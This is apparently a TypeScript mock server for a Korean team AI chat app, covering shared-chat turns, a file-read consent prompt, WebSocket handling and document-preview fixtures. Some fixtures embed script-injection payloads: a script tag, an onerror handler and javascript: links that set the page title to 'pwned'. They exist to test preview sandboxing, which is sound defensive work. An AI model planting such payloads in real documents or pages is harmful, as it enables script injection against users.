    })
    over('createUploadSession', (c, base) => {
      const target = c.body.target as { kind: string; chatId?: string }
      if (target.kind === 'attachment' && shared(target.chatId) && !this.peopleShared.has(target.chatId!)) uploadFolder(target.chatId!, c.user)
      return base(c)
    })
    over('completeUploadSession', async (c, base) => {
      const s = this.uploads.get(c.params.id!)
      if (!s || s.target.kind !== 'attachment' || !shared(s.target.chatId) || this.peopleShared.has(s.target.chatId)) return base(c)
      const out = await base(c) as { kind: 'attachment'; attachment: Attachment }
      // the base kept it as an upload of the person's own folder: it goes to the project folder instead
      const a = this.attachments.get(out.attachment.id)!
      this.attachments.delete(a.id)
      this.files.delete(a.path)
      return { kind: 'attachment', attachment: saveShared(s.target.chatId, s.target.name, a.data, c.user) }
    })

    /** one turn at a time: someone else's (409 shared_chat_busy, naming them) or my own */
    const notBusy = (s: { runner: string | null }, u: User) => {
      if (s.runner && s.runner !== u.id) fail('conflict', 409, `${nameOf(s.runner)}님의 질문에 답하는 중이에요. 끝나면 보낼 수 있어요.`, undefined, { reason: 'shared_chat_busy' })
      if (s.runner) fail('conflict', 409, '이 채팅은 아직 답하는 중이에요.')
    }
    const mayContinue = (u: User, chatId: string) => {
      view(chatOf(chatId), u)
      if (this.allConfidential) fail('conflict', 409, CHAT_TEXT.sharedChatSafeOps.ko, undefined, { reason: 'safe_ops' })
    }
    // a chat shared with people takes its own files too (server routes/chats.ts sharedAttachment: source 'chat')
    const teamOnly = (ids: string[], chatId?: string) => {
      const atts = ids.map((id) => this.attachments.get(id)).filter((a): a is NonNullable<typeof a> => !!a)
      if (atts.some((a) => a.source !== 'team' && !(a.source === 'chat' && chatId && this.peopleShared.has(chatId)))) fail('conflict', 409, CHAT_TEXT.sharedChatUpload.ko, undefined, { reason: 'shared_chat_upload' })
      return atts.map(({ data: _d, ...rest }) => rest)
    }
    const ownOnly = (m: Message | undefined, u: User) => {
      if (m?.author?.id !== u.id) fail('forbidden', 403, '공유 채팅에서는 내 메시지만 고치거나 다시 답하게 할 수 있어요.', undefined, { reason: 'shared_chat_own_messages' })
    }
    const started = (user: Message | null, assistant: Message) => ({ status: 202, body: { userMessage: user ? this.view(user) : null, assistantMessage: this.view(assistant), turnId: assistant.turnId, queuePosition: 0, queueEpoch: this.epoch, queueRevision: this.queueRevision } })

    /** how many of my messages wait in a shared chat (server/src/chat/shared-waiting.ts); the others hear how many */
    h.putChatWaiting = (c) => {
      const chatId = c.params.id!
      mayContinue(c.user, chatId)
      if (!shared(chatId)) return { status: 204, body: null }
      const places = this.freshWaiting(chatId)
      const old = places.get(c.user.id)
      const n = Math.min(50, Number((c.body as { count: number }).count))
      if (n) places.set(c.user.id, { since: old?.since ?? Date.now(), seen: Date.now(), count: n })
      else places.delete(c.user.id)
      this.sharedWaitingPlaces.set(chatId, places)
      if (!!old !== !!n) this.publish({ type: 'chat.updated', data: { chatId, change: 'updated', chat: chatOf(chatId) } })
      return { status: 204, body: null }
    }
    over('sendMessage', (c, base) => {
      const s = shared(c.params.id)
      if (!s) return base(c)
      const again = this.messages.find((m) => (m as Message & { cmid?: string }).cmid === c.body.clientMessageId)
      if (again) fail('conflict', 409)
      mayContinue(c.user, c.params.id!)
      notBusy(s, c.user)
      // whoever has waited longer goes first (409 shared_chat_next, naming them)
      const places = this.freshWaiting(c.params.id!)
      const mine = places.get(c.user.id)?.since ?? Infinity
      const first = [...places].filter(([id, p]) => id !== c.user.id && p.since < mine).sort((a, b) => a[1].since - b[1].since)[0]
      if (first) fail('conflict', 409, '다른 사람의 메시지가 먼저 기다리고 있어요. 그다음에 보낼게요.', undefined, { reason: 'shared_chat_next' })
      places.delete(c.user.id)
      const chat = chatOf(c.params.id!)
      const attachments = teamOnly(c.body.attachmentIds as string[], c.params.id)
      // `after` (a waiting message): the newest end of the branch through it
      const newestUnder = (id: string): string => { let cur = id; for (;;) { const kids = this.messages.filter((m) => m.chatId === chat.id && m.parentId === cur); if (!kids.length) return cur; cur = kids.at(-1)!.id } }
      const after = c.body.parentId === undefined && typeof c.body.after === 'string' ? (c.body.after as string) : null
      const parentId = after ? newestUnder(after) : c.body.parentId ?? this.activeLeaf.get(chat.id) ?? null
      const user = this.message({ chatId: chat.id, role: 'user', parentId, content: c.body.content, attachments, author: { id: c.user.id, name: c.user.name } })
      ;(user as Message & { cmid?: string }).cmid = c.body.clientMessageId
      // a group chat's quote (답장) and mentions, as the server keeps them
      if (c.body.replyTo) { const q = this.quoteOf(chat.id, c.body.replyTo); if (!q) fail('not_found', 404); user.replyTo = q! }
      if (c.body.mentions?.length) user.mentions = c.body.mentions
      // a mention in a question to Trina: its notice opens /c/<chat>/m/<id> (server chat/message-notices.ts chatMessagePath)
      for (const uid of new Set((c.body.mentions ?? []) as string[])) if (uid !== c.user.id) this.note(uid, { kind: 'chat_mention', chatId: chat.id, peopleId: user.id, byId: c.user.id, question: true })
      return started(user, this.sharedTurn(chat, c.user, c.body.content, user.id))
    })
    over('regenerate', (c, base) => {
      const s = shared(c.params.id)
      if (!s) return base(c)
      mayContinue(c.user, c.params.id!)
      const old = this.messages.find((m) => m.id === c.params.messageId) ?? fail('not_found', 404)
      const question = this.messages.find((m) => m.id === old.parentId)
      ownOnly(question, c.user)
      notBusy(s, c.user)
      return started(null, this.sharedTurn(chatOf(c.params.id!), c.user, question!.content, question!.id))
    })
    over('editMessage', (c, base) => {
      const s = shared(c.params.id)
      if (!s) return base(c)
      mayContinue(c.user, c.params.id!)
      const old = this.messages.find((m) => m.id === c.params.messageId) ?? fail('not_found', 404)
      ownOnly(old, c.user)
      notBusy(s, c.user)
      const attachments = teamOnly(c.body.attachmentIds as string[])
      const user = this.message({ chatId: old.chatId, role: 'user', parentId: old.parentId, content: c.body.content, attachments, author: { id: c.user.id, name: c.user.name } })
      return started(user, this.sharedTurn(chatOf(c.params.id!), c.user, c.body.content, user.id))
    })
    over('selectBranch', (c, base) => {
      if (shared(c.params.id)) mayContinue(c.user, c.params.id!)
      return base(c)
    })
    over('stop', (c, base) => {
      const s = shared(c.params.id)
      if (!s) return base(c)
      view(chatOf(c.params.id!), c.user)
      if (s.runner && s.runner !== c.user.id) fail('forbidden', 403, '질문한 사람만 이 답변을 멈출 수 있어요.', undefined, { reason: 'shared_chat_runner' })
      const out = base(c)
      this.sharedHolds.get(c.params.id!)?.()
      this.sharedHolds.delete(c.params.id!)
      return out
    })

    // "프로젝트 멤버와 공유" (server/src/chat/share-chat.ts, short): a chat of mine in a team project that shares its
    // chats. The press is the approval: nothing it read holds it back; `ask` asks the one question first (how many). The
    // key is stale after POST /__test/share-changed.
    const no = (reason: string, message: string): never => fail('conflict', 409, message, undefined, { reason })
    h.shareChat = (c) => {
      const chat = chatOf(c.params.id!)
      if (this.sharedChats.has(chat.id)) { view(chat, c.user); no('already_shared', '이미 프로젝트 멤버와 공유한 채팅이에요.') }
      if (othersPrivate(chat.id, c.user) || chat.deletedAt) fail('not_found', 404)
      if (this.allConfidential || chat.confidential) no('safe_ops', CHAT_TEXT.chatShareSafeOps.ko)
      const p = chat.projectId ? this.projects.find((x) => x.id === chat.projectId) : undefined
      if (!p || this.access(p.folderPath, c.user) === 'none') return no('project_not_sharing', '이 채팅은 채팅을 공유하는 팀 프로젝트에 있지 않아요. 그런 프로젝트로 옮긴 뒤에 공유해 주세요.')
      if (p.folderPath.startsWith('users/')) no('project_personal', '개인 프로젝트의 채팅은 공유할 수 없어요.')
      if (p.inTrash) no('project_in_trash', '이 프로젝트의 폴더가 휴지통에 있어요.')
      if (chat.runState !== 'idle') no('chat_busy', '답변이 아직 진행 중이에요. 끝난 뒤에 공유해 주세요.')
      const others = this.sharedAudience(p).filter((u) => u.id !== c.user.id)
      const confirmKey = `mock-share-${chat.id}-${this.shareEpoch}-${others.length}`
      // `ask` (the title menu): the one question first
      if ((c.body.ask || c.body.confirmKey !== undefined) && c.body.confirmKey !== confirmKey) {
        return { status: 'confirm', audience: others.length, confirmKey, ...(c.body.confirmKey !== undefined ? { reason: 'changed' as const } : {}) }
      }
      this.sharedChats.set(chat.id, { by: { id: c.user.id, name: c.user.name }, projectId: p.id, runner: null, waiting: false })
      chat.updatedAt = now()
      this.publish({ type: 'chat.updated', data: { chatId: chat.id, change: 'updated', chat } })
      return { status: 'shared', chat: view(chat, c.user) }
    }
    return true
  }

  /** A turn of `user` in a shared chat: the scripted answer (see above), its events to `user` only. */
  sharedTurn(chat: Chat, user: User, prompt: string, parentId: string): Message {
    const s = this.sharedChats.get(chat.id)!
    const turnId = uuidv7()
    const assistant = this.message({ chatId: chat.id, role: 'assistant', parentId, status: 'streaming', turnId, engine: chat.engine })
    this.activeLeaf.set(chat.id, assistant.id)
    s.runner = user.id
    chat.runState = 'running'
    chat.updatedAt = now()
    if (!chat.title) chat.title = mockTitle(prompt, chat)
    this.queueRevision++
    this.publish({ type: 'chat.updated', data: { chatId: chat.id, change: 'updated', chat } })
    const gen = this.generation
    this.runSharedTurn(chat, user, prompt, assistant).catch((e) => { if (gen === this.generation) console.error('mock shared turn failed', e) })
    return assistant
  }

  async runSharedTurn(chat: Chat, user: User, prompt: string, assistant: Message) {
    const s = this.sharedChats.get(chat.id)!
    const chatId = chat.id
    const turnId = assistant.turnId!
    const gen = this.generation
    const pub = (ev: ServerEventInput) => {
      if (gen !== this.generation) throw new Error('mock was reset')
      this.publish(ev)
    }
    const put = (st: Step) => {
      assistant.steps = [...assistant.steps.filter((x) => x.id !== st.id), st]
      pub({ type: 'message.step', data: { chatId, messageId: assistant.id, step: st } })
    }
    await sleep(60)
    pub({ type: 'queue.position', data: { chatId, messageId: assistant.id, turnId, position: 0, epoch: this.epoch, revision: ++this.queueRevision } })
    let text = '네, 정리했어요.\n\n- 출시는 다음 주 화요일이에요.\n- 안내 문구는 마케팅 폴더의 계획을 따라요.'
    if (/readcard/i.test(prompt)) {
      // like chat/turn.ts confirmSharedRead: a place some of the chat's people cannot read waits for the sender's yes
      const read: Step = { id: 'r1', kind: 'tool', tool: 'read', label: '파일 읽기 · finance/2026/q3.csv', status: 'running', startedAt: now(), endedAt: null }
      put(read)
      const people = this.sharedAudience(this.projects.find((p) => p.id === s.projectId)!)
      const blind = people.filter((u) => this.access('finance/2026/q3.csv', u) === 'none').length
      const requestId = `shared-read-${turnId}`
      const request: TurnRequest = {
        kind: 'ask_user', origin: 'server', requestId, allowText: false, multiple: false,
        question: `AI가 finance/2026/q3.csv를 읽으려고 해요. 이 채팅을 보는 ${people.length}명 중 ${blind}명은 이곳을 열 수 없어요. 읽으면 찾은 내용이 이 채팅에 남아, 나중에 볼 수 있게 되는 사람을 포함해 이 채팅을 보는 모두가 보게 돼요.`,
        options: [{ label: '읽고 공유하기', value: 'share' }, { label: '읽지 않기', value: 'skip' }],
        expiresAt: new Date(Date.now() + 600_000).toISOString(),
      }
      this.openAsks.set(turnId, { turnId, chatId, messageId: assistant.id, request })
      s.waiting = true
      pub({ type: 'turn.request', data: { turnId, chatId, messageId: assistant.id, request } })
      pub({ type: 'chat.updated', data: { chatId, change: 'updated', chat, notify: 'card' } })
      const answer = await new Promise((r) => this.pendingAsk.set(turnId, r))
      if (gen !== this.generation) return
      this.openAsks.delete(turnId)
      s.waiting = false
      // (no chatId in it: to the runner here)
      this.sharedSend((uid) => (uid === user.id ? { type: 'turn.request.closed', data: { turnId, requestId, reason: 'answered' } } : null))
      pub({ type: 'chat.updated', data: { chatId, change: 'updated', chat } })
      const yes = answer === 'share' || (Array.isArray(answer) && answer[0] === 'share')
      put({ ...read, status: 'ok', endedAt: now(), ...(yes ? {} : { label: '이 채팅을 보는 모두가 열 수 있는 곳이 아니라서 읽지 않았어요' }) })
      text = yes ? '3분기 금액은 100이에요 (finance/2026/q3.csv).' : '그 파일은 읽지 않았어요. 프로젝트 멤버 모두가 볼 수 있는 자료로만 답할게요.'
    }
    const half = Math.ceil(text.length / 2)
    // "hold": the first half is written before the answer waits, so the others see it as it is written
    // (docs/decisions/20261118-shared-chat-live-answers.md)
    const held = /hold/i.test(prompt) && !this.stopped.has(turnId)
    if (held) {
      pub({ type: 'message.delta', data: { chatId, messageId: assistant.id, offset: 0, text: text.slice(0, half) } })
      assistant.content = text.slice(0, half)
      await new Promise<void>((r) => this.sharedHolds.set(chatId, r))
    }
    if (gen !== this.generation) return
    if (!this.stopped.has(turnId)) {
      if (!held) pub({ type: 'message.delta', data: { chatId, messageId: assistant.id, offset: 0, text: text.slice(0, half) } })
      await sleep(30)
      pub({ type: 'message.delta', data: { chatId, messageId: assistant.id, offset: half, text: text.slice(half) } })
      assistant.content = text
    }
    assistant.status = this.stopped.has(turnId) ? 'stopped' : 'done'
    assistant.usage = { inputTokens: 100, outputTokens: 50, costUsd: 0.001 }
    assistant.model = 'claude-sonnet'
    assistant.engine = 'claude-code'
    pub({ type: 'message.done', data: { chatId, messageId: assistant.id, status: assistant.status, message: this.view(assistant) } })
    s.runner = null
    chat.runState = 'idle'
    chat.updatedAt = now()
    this.queueRevision++
    pub({ type: 'chat.updated', data: { chatId, change: 'updated', chat } })
  }

  /** a socket's data from its upgrade request (also used by web/demo/, which runs this mock in the browser) */
  socketData(req: Request): WsData {
    const url = new URL(req.url)
    const user = this.userOf(req)
    const after = url.searchParams.get('after')
    return { user: user?.id ?? '', windowId: url.searchParams.get('windowId') ?? '', epoch: url.searchParams.get('epoch'), after: after === null ? null : Number(after) }
  }

  /** the WebSocket protocol's server side (hello / resume / reset, presence, ping), for Bun.serve and web/demo/ */
  socketOpen(ws: MockSocket) {
    if (!ws.data.user) { ws.close(WsClose.unauthorized, 'sign in'); return }
    this.sockets.add(ws)
    const hello = (resumed: boolean) => JSON.stringify({ type: 'hello', epoch: this.epoch, seq: this.seq, resumed, windowId: ws.data.windowId, serverVersion: this.serverVersion, pingIntervalMs: 20000 })
    const { epoch, after } = ws.data
    if (epoch && epoch !== this.epoch) {
      ws.send(hello(false))
      ws.send(JSON.stringify({ type: 'reset', epoch: this.epoch, seq: this.seq, reason: 'epoch_mismatch' }))
    } else if (epoch && after !== null) {
      const oldest = this.buffer[0]?.seq ?? this.seq + 1
      if (after + 1 < oldest) {
        ws.send(hello(false))
        ws.send(JSON.stringify({ type: 'resync', epoch: this.epoch, seq: this.seq, reason: 'buffer_overflow' }))
      } else {
        ws.send(hello(true))
        for (const b of this.buffer) if (b.seq > after) ws.send(b.text)
      }
    } else ws.send(hello(false))
    // who is online or away: the whole list after the hello and any replay (server/src/realtime/presence.ts)
    ws.send(JSON.stringify(PresenceFrame.parse({ type: 'presence', full: true, people: [...this.presence].map(([id, state]) => ({ id, state })) })))
  }

  socketMessage(ws: MockSocket, msg: string | Uint8Array) {
    const f = JSON.parse(String(msg)) as { type: string; t?: number; state?: string; roomId?: string; threadRootId?: string | null; typing?: boolean }
    if (f.type === 'ping') ws.send(JSON.stringify({ type: 'pong', t: f.t ?? 0 }))
    if (f.type === 'room.typing') this.typingSent.push({ user: ws.data.user, roomId: String(f.roomId), threadRootId: f.threadRootId ?? null, typing: !!f.typing, at: Date.now() })
    if (f.type === 'presence') this.presenceSent.push({ user: ws.data.user, windowId: ws.data.windowId, state: String(f.state) })
  }

  socketClose(ws: MockSocket) {
    this.sockets.delete(ws)
  }

  serve(port: number, dist: string) {
    const self = this
    return Bun.serve<WsData, never>({
      port,
      hostname: '127.0.0.1',
      async fetch(req, server) {
        const url = new URL(req.url)
        if (url.pathname === WS_PATH) {
          const ok = server.upgrade(req, { data: self.socketData(req), headers: { 'sec-websocket-protocol': 'mycel.v1' } })
          return ok ? undefined : new Response('upgrade failed', { status: 400 })
        }
        const res = await self.handle(req, dist)
        if (!url.pathname.startsWith('/api/')) return res
        // marks an answer of this server: an /api answer without it was given in the browser (test/e2e/coverage-report.ts)
        const marked = new Response(res.body, res)
        marked.headers.set(MOCK_ANSWER_HEADER, '1')
        return marked
      },
      websocket: {
        open: (ws) => { self.socketOpen(ws) },
        message: (ws, msg) => self.socketMessage(ws, msg),
        close: (ws) => self.socketClose(ws),
      },
    })
  }
}

function mimeOf(path: string): string | null {
  const e = path.toLowerCase().split('.').pop() ?? ''
  return ({ md: 'text/markdown', csv: 'text/csv', txt: 'text/plain', html: 'text/html', png: 'image/png', jpg: 'image/jpeg', jpeg: 'image/jpeg', gif: 'image/gif', webp: 'image/webp', pdf: 'application/pdf', json: 'application/json' } as Record<string, string>)[e] ?? null
}

type MockIntegration = Omit<Integration, 'hasSecret' | 'canManage'> & { ownerId: string | null; checks: number; disabledTools: string[] }
const NO_ACCESS: IntegrationAccess = { everyone: false, groups: [], users: [] }
/** what the fake MCP server offers: two tools at first, a third once it is checked again */
const FAKE_MCP_TOOLS: IntegrationTool[] = [
  { name: 'search_pages', title: 'Search pages', description: 'Find pages by words in their title or text.', readOnly: true },
  { name: 'create_page', title: 'Create page', description: 'Create a new page in a workspace.', readOnly: false },
  { name: 'get_page', title: null, description: 'Read one page with its blocks.', readOnly: true },
]
/** like server/src/web-fetch.ts resolveTarget (by name only here): this computer and office networks are refused */
const privateHost = (h: string) => h === 'localhost' || h.endsWith('.localhost') || h.endsWith('.local') || h.endsWith('.internal') || /^(127|10)\./.test(h) || /^192\.168\./.test(h) || /^172\.(1[6-9]|2\d|3[01])\./.test(h) || h === '[::1]'

function defaultSettings(): TeamSettings {
  return { teamName: 'Acme', defaultLocale: 'ko', defaultEngine: 'claude-code', defaultModel: null, concurrency: 2, updateChannel: 'stable', updateWindow: null, auditRetentionDays: 365, fileHistoryRetentionDays: 90, trashRetentionDays: 30, chatTrashRetentionDays: 7, timeZone: 'Asia/Seoul', browserAllowAll: true, webAllowAll: true, personalIntegrations: true, aiVision: true, aiSubagents: true, roomAlwaysAllow: true, projectCreators: 'members', guestFileMax: '100mb', memberFileShares: true, oftenAsked: true, answerStepLimit: 150, speechProvider: 'local', speechModel: 'openai/whisper-large-v3-turbo', aiMediaTranscripts: null, introDeckTier: 'standard', recommendedTools: [] }
}

/** What the real server's securityHeaders() middleware adds to every non-/api response (server/src/http/middleware.ts). */
function pageHeaders(res: Response): Response {
  const h = new Headers(res.headers)
  h.set('X-Content-Type-Options', 'nosniff')
  h.set('Referrer-Policy', 'same-origin')
  h.set('X-Frame-Options', 'DENY')
  h.set('Cross-Origin-Opener-Policy', 'same-origin')
  return new Response(res.body, { status: res.status, headers: h })
}

/** Playwright's Chromium (its headless shell) kills the page's renderer as soon as a service worker calls the Badging
 * API; Chrome, full Chromium and Electron do not. web/pwa/sw.js clears the icon badge whenever the account changes
 * (`push.invalidate`, sent at every sign-out), so the worker served here gets no-op setAppBadge / clearAppBadge in
 * front of it and is otherwise the built file. Its badge logic is tested in test/unit/push-worker.test.ts. */
const NO_WORKER_BADGE = "for (const k of ['setAppBadge', 'clearAppBadge']) if (typeof self.navigator?.[k] === 'function') Object.defineProperty(self.navigator, k, { configurable: true, value: async () => {} });\n"
function withoutHeader(headers: Headers, name: string): Headers {
  const h = new Headers(headers)
  h.delete(name)
  return h
}

async function withoutWorkerBadge(res: Response): Promise<Response> {
  const h = new Headers(res.headers)
  h.delete('content-length')
  return new Response(NO_WORKER_BADGE + (await res.text()), { status: res.status, headers: h })
}

/** pandoc's docx with an altChunk (an HTML part docx-preview would draw in an unsandboxed srcdoc iframe). */
function withAltChunk(docx: string): boolean {
  const dir = `${docx}.d`
  try {
    fs.rmSync(dir, { recursive: true, force: true })
    if (Bun.spawnSync(['unzip', '-q', docx, '-d', dir]).exitCode !== 0) return false
    fs.writeFileSync(`${dir}/word/chunk.html`, '<html><body><p>alt chunk</p><script>top.document.title = "pwned-altchunk"</script><img src="x" onerror="top.document.title = \'pwned-altchunk\'"></body></html>')
    const doc = `${dir}/word/document.xml`
    fs.writeFileSync(doc, fs.readFileSync(doc, 'utf8').replace('</w:body>', '<w:altChunk r:id="rIdAlt1"/></w:body>').replace(/(<w:sectPr[\s\S]*?<\/w:sectPr>)(<w:altChunk r:id="rIdAlt1"\/>)/, '$2$1'))
    const rels = `${dir}/word/_rels/document.xml.rels`
    fs.writeFileSync(rels, fs.readFileSync(rels, 'utf8').replace('</Relationships>', '<Relationship Id="rIdAlt1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/aFChunk" Target="chunk.html"/></Relationships>'))
    const types = `${dir}/[Content_Types].xml`
    fs.writeFileSync(types, fs.readFileSync(types, 'utf8').replace('</Types>', '<Override PartName="/word/chunk.html" ContentType="text/html"/></Types>'))
    fs.rmSync(docx)
    return Bun.spawnSync(['zip', '-q', '-r', '-X', docx, '.'], { cwd: dir }).exitCode === 0
  } finally {
    fs.rmSync(dir, { recursive: true, force: true })
  }
}

let office: [string, Uint8Array][] | null = null
/** PDF / xlsx / docx / pptx samples for the preview tests (docx and pptx need pandoc; skipped without it). */
function officeFixtures(): [string, Uint8Array][] {
  if (office) return office
  const out: [string, Uint8Array][] = [['docs/handbook.pdf', makePdf(['Company Handbook 2026', 'Section 1: Working hours are flexible.'])]]
  // PDFs pdf.js can only draw with its data files (web/src/lib/pdfjs-assets.ts): Korean text in a font the file does
  // not embed, a fax-style scan (CCITT) and a JPEG 2000 scan
  out.push(['docs/quote-form.pdf', makeCidPdf(['견적서 2026', '공급가액 합계 1,500,000원'])])
  out.push(['docs/scan-fax.pdf', makeImagePdf(CCITT_SCAN)])
  out.push(['docs/scan-jpeg2000.pdf', makeImagePdf(JPX_SCAN)])
  const wb = XLSX.utils.book_new()
  XLSX.utils.book_append_sheet(wb, XLSX.utils.aoa_to_sheet([['month', 'spend'], ['July', 1200], ['August', 900]]), 'Q3 spend')
  out.push(['docs/spend.xlsx', new Uint8Array(XLSX.write(wb, { type: 'array', bookType: 'xlsx' }) as ArrayBuffer)])
  // the files an answer's "참고한 파일" points into (a page, a sheet range, a slide): long enough to scroll
  out.push(['docs/sources/report.pdf', makePagedPdf(Array.from({ length: 6 }, (_, i) => [`Sales report page ${i + 1}`, ...Array.from({ length: 30 }, (_, k) => `line ${k + 1} of page ${i + 1}`)]))])
  const budget = XLSX.utils.book_new()
  XLSX.utils.book_append_sheet(budget, XLSX.utils.aoa_to_sheet([['summary'], ['see 매출']]), '요약')
  XLSX.utils.book_append_sheet(budget, XLSX.utils.aoa_to_sheet([['month', 'channel', 'spend'], ...Array.from({ length: 80 }, (_, i) => [`m${i + 1}`, i % 2 ? 'naver' : 'instagram', 1000 + i])]), '매출')
  out.push(['docs/sources/budget.xlsx', new Uint8Array(XLSX.write(budget, { type: 'array', bookType: 'xlsx' }) as ArrayBuffer)])
  // a sheet whose cells link to javascript: and to a web page
  const links = XLSX.utils.aoa_to_sheet([['evil cell', 'web cell']])
  links.A1!.l = { Target: 'javascript:top.document.title="pwned-xlsx"' }
  links.B1!.l = { Target: 'https://example.com/sheet' }
  const wb2 = XLSX.utils.book_new()
  XLSX.utils.book_append_sheet(wb2, links, 'links')
  out.push(['docs/links.xlsx', new Uint8Array(XLSX.write(wb2, { type: 'array', bookType: 'xlsx' }) as ArrayBuffer)])
  const docs = [
    ['brand.docx', 'docx', '# Brand guidelines\n\nPrimary color: mint.\n'],
    ['kickoff.pptx', 'pptx', '# Q4 kickoff\n\n- Launch in November\n'],
    ['sources/deck.pptx', 'pptx', Array.from({ length: 6 }, (_, i) => `## Deck slide ${i + 1}\n\n- point ${i + 1}\n`).join('\n')],
    ['links.docx', 'docx', '# Links\n\n[evil link](javascript:top.document.title="pwned-docx") and [web link](https://example.com/doc) and [app link](/admin/members)\n'],
  ] as const
  for (const [name, to, md] of docs) {
    try {
      const tmp = `${process.env.TMPDIR ?? '/tmp'}/mycel-mock-${process.pid}-${name.replace(/\//g, '-')}`
      const p = Bun.spawnSync(['pandoc', '-f', 'markdown', '-t', to, '-o', tmp], { stdin: enc.encode(md) })
      if (p.exitCode === 0 && (name !== 'links.docx' || withAltChunk(tmp))) {
        out.push([`docs/${name}`, new Uint8Array(fs.readFileSync(tmp))])
        fs.rmSync(tmp, { force: true })
      }
    } catch { /* no pandoc: no docx/pptx sample */ }
  }
  return (office = out)
}

/** The file list's status on a new mock team: on, 1,240 files listed, 18 waiting, last run last night, the team AI
 * account "Team Claude" signed in by Dana. */
function mockFileList(): FileListStatus {
  const night = new Date(); night.setHours(3, 12, 0, 0); if (night.getTime() > Date.now()) night.setDate(night.getDate() - 1)
  const next = new Date(night.getTime() + 24 * 3600_000 - 70 * 60_000)
  return {
    enabled: true, forcedOff: false, running: false, listed: 1240, waiting: 18,
    lastRun: { startedAt: night.toISOString(), endedAt: new Date(night.getTime() + 9 * 60_000).toISOString(), trigger: 'nightly', read: 96, stoppedBy: 'done' },
    nextRunAt: next.toISOString(), problem: null,
    signIn: { engine: 'claude-code', model: 'haiku', kind: 'team', label: 'Team Claude', by: 'Dana' },
  }
}
